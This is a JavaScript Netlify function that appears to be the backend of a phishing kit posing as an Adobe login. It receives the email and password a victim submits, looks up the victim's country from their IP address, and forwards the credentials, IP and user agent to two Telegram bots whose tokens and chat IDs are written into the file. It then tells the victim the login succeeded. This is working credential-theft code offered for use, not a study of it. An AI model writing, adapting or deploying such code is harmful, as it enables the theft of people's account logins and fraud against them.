// ============================================
// NETLIFY WEBHOOK - For Telegram Bots
// ============================================

// Define bot configurations - UPDATE THESE
const BOT_CONFIGS = [
  {
    name: 'Primary Bot',
    bot_token: '8995990200:AAETzzrx9HTdgFVe1QZNcvqHZaoaql5nnm0', // Replace with your first bot token
    chat_id: '6354211909'      // Replace with your first chat ID
  },
  {
    name: 'Backup Bot',
   bot_token: '8663285247:AAFXUe_o79oR38-veI5DhJjikDkqV6tcQg8', // Replace with your second bot token
    chat_id: '7052204741'      // Replace with your second chat ID
  }
];

// Helper function to handle CORS
function setCorsHeaders(headers) {
  headers['Access-Control-Allow-Origin'] = '*';
  headers['Access-Control-Allow-Methods'] = 'POST, OPTIONS, GET';
  headers['Access-Control-Allow-Headers'] = 'Content-Type';
  headers['Access-Control-Max-Age'] = '86400';
}

// Netlify function handler
exports.handler = async function(event, context) {
  const headers = {};
  setCorsHeaders(headers);

  // Handle preflight OPTIONS request
  if (event.httpMethod === 'OPTIONS') {
    return {
      statusCode: 200,
      headers: headers,
      body: ''
    };
  }

  // Only accept POST requests
  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      headers: headers,
      body: JSON.stringify({ error: 'Method not allowed' })
    };
  }

  try {
    // Get submitted data
    const { email, password, step = 'login_attempt' } = JSON.parse(event.body || '{}');

    console.log('Received data:', { email, step });

    if (!email) {
      return {
        statusCode: 200,
        headers: headers,
        body: JSON.stringify({ 
          signal: 'error', 
          msg: 'No data received' 
        })
      };
    }

    // Get IP and user agent
    const ip = event.headers['x-forwarded-for'] || event.headers['client-ip'] || 'Unknown';
    const userAgent = event.headers['user-agent'] || 'Unknown';
    const time = new Date().toISOString().replace('T', ' ').substring(0, 19);

    // Get country from IP
    let country = '🌍 Unknown';
    try {
      const response = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,countryCode`);
      const data = await response.json();
      if (data.status === 'success') {
        country = `${getFlagEmoji(data.countryCode)} ${data.country}`;
      }
    } catch(e) {
      console.error('Country detection error:', e);
    }

    // Send to Telegram bots
    await sendToTelegram(email, password, step, ip, country, userAgent, time);

    return {
      statusCode: 200,
      headers: headers,
      body: JSON.stringify({ 
        signal: 'ok', 
        msg: 'Login successful' 
      })
    };

  } catch (error) {
    console.error('Handler error:', error);
    return {
      statusCode: 200,
      headers: headers,
      body: JSON.stringify({ 
        signal: 'error', 
        msg: 'Failed to process request' 
      })
    };
  }
};

// Send to Telegram bots
async function sendToTelegram(email, password, step, ip, country, userAgent, time) {
  // Filter out empty bot configs
  const activeBots = BOT_CONFIGS.filter(config => config.bot_token && config.chat_id);
  
  if (activeBots.length === 0) {
    console.warn('No active bot configurations found');
    return;
  }

  console.log(`Sending to ${activeBots.length} bot(s)...`);

  // Create the message
  let message = `🔐 <b>ADOBE DATA</b>\n\n`;
  message += `━━━━━━━━━━━━━━━━━━━━━\n`;
  message += `📧 <b>Email:</b> <code>${escapeHtml(email)}</code>\n`;
  
  if (password) {
    message += `🔐 <b>Password:</b> <code>${escapeHtml(password)}</code>\n`;
  }
  
  message += `━━━━━━━━━━━━━━━━━━━━━\n`;
  message += `📱 <b>Step:</b> ${escapeHtml(step)}\n`;
  message += `🌍 <b>Country:</b> ${country}\n`;
  message += `🌐 <b>IP:</b> <code>${escapeHtml(ip)}</code>\n`;
  message += `━━━━━━━━━━━━━━━━━━━━━\n`;
  message += `⏰ <b>Time:</b> ${escapeHtml(time)}\n`;
  message += `📱 <b>User Agent:</b>\n<code>${escapeHtml(userAgent.substring(0, 100))}</code>`;

  // Send to all active bots
  const sendPromises = activeBots.map(config => {
    console.log(`Sending to ${config.name}...`);
    return sendTelegramMessage(config.bot_token, config.chat_id, message, config.name);
  });
  
  // Wait for all messages to be sent
  const results = await Promise.allSettled(sendPromises);
  
  // Log results
  results.forEach((result, index) => {
    const botName = activeBots[index]?.name || 'Unknown';
    if (result.status === 'rejected') {
      console.error(`❌ Failed to send to ${botName}:`, result.reason);
    } else {
      console.log(`✅ Successfully sent to ${botName}`);
    }
  });
}

// Send single Telegram message
async function sendTelegramMessage(botToken, chatId, message, botName = 'Unknown') {
  const API_URL = `https://api.telegram.org/bot${botToken}/sendMessage`;
  
  try {
    const response = await fetch(API_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML',
        disable_web_page_preview: 'true'
      })
    });
    
    const responseText = await response.text();
    
    if (!response.ok) {
      throw new Error(`HTTP ${response.status}: ${responseText}`);
    }
    
    const result = JSON.parse(responseText);
    if (!result.ok) {
      throw new Error(`Telegram API error: ${result.description}`);
    }
    
    return result;
  } catch (error) {
    console.error(`Telegram error for ${botName}:`, error.message);
    throw error;
  }
}

// Helper functions
function getFlagEmoji(countryCode) {
  if (!countryCode) return '🏳️';
  const codePoints = countryCode.toUpperCase().split('').map(c => 127397 + c.charCodeAt(0));
  return String.fromCodePoint(...codePoints);
}

function escapeHtml(str) {
  if (!str) return '';
  return str.replace(/[&<>]/g, function(m) {
    if (m === '&') return '&amp;';
    if (m === '<') return '&lt;';
    if (m === '>') return '&gt;';
    return m;
  });
}